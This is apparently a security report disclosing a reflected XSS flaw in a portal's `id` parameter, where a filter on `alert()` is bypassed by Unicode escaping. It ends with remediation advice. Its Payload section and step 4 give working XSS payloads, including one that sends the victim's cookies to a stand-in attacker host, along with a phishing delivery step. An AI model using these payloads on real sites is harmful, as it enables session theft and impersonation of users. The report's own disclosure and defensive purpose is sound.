## Title
Unauthenticated Reflected XSS in `id` Parameter Bypasses Function Filter via Unicode Escaping Allows Arbitrary JavaScript Execution

## OWASP - Vulnerability
OWASP Top 10 2025 - A05 Injection

## Description
An unauthenticated Reflected Cross-Site Scripting (`XSS`) vulnerability exists in the portal page at `https://portal.pwnedbox.site/`. The id parameter reflects user input into the HTTP response without context-aware output encoding. The filter blocks the literal `alert()` function, but it is bypassable using Unicode escaping `(\u0061lert(1))`, executing arbitrary JavaScript in a victim's browser.

## Vulnerable Endpoint
`https://portal.pwnedbox.site/`

## Payload Used
```
  cybrnoob'"<><imG src=x onerror=\u0061lert(1)>
  cybrnoob'"<><iMg src=x onerror=\u0066etch('https://attacker.tld/steal?c='+document.cookie)>
```
## POC / Steps to Reproduce
1. Initial recon helped disover the following parameters as seen in the screenshot below.
    <img width="1047" height="115" alt="Screenshot 2026-11-29 at 9 53 50 PM" src="https://github.com/user-attachments/assets/5d81ac72-122f-4c40-beb1-7b71a5674e60" />

2. It was found the `id` parameter reflects its value in the source code.
    <img width="549" height="256" alt="Screenshot 2026-11-29 at 9 53 39 PM" src="https://github.com/user-attachments/assets/c82ce435-fe32-4fe9-8367-8218c5d8a8aa" />

3. Attempt to inject the same payload `alert(1)` by URL Encoding `\u0061lert(1)`
    <img width="960" height="540" alt="SCR-20261129-szvo" src="https://github.com/user-attachments/assets/fd818b01-c3cc-4391-86d8-dd4e6725a777" />
    <img width="960" height="540" alt="SCR-20261129-szwx" src="https://github.com/user-attachments/assets/987a89fe-e450-40a1-b671-1a0f65c813bd" />
    
4. Craft a weaponized URL (e.g., `https://portal.pwnedbox.site/?academy=<iMg src=x onerror=\u0066etch('https://attacker.tld/steal?c='+document.cookie)>`) and deliver it to a victim via phishing, malicious link, or social engineering; upon opening the link, the payload executes in the victim's browser origin without any user interaction beyond clicking the link.

## Impact / Risk
1. An attacker can steal session cookies and impersonate the victim.
2. Malicious script can display fake login forms and steal credentials.
3. The script can redirect users, alter page content, or perform actions on their behalf.

## Recommendation
1. Never trust any user input. Treat the `id` parameter and all other settings parameters as untrusted.
2. Sanitize the input and remove HTML tags server-side instead of relying on a case-sensitive blocklist.
3. Apply context-aware HTML encoding on output so reflected input is rendered as text and never as executable markup.
4. Use a vetted encoding library, add a restrictive Content Security Policy, and set HttpOnly and SameSite on session cookies as defense in depth.
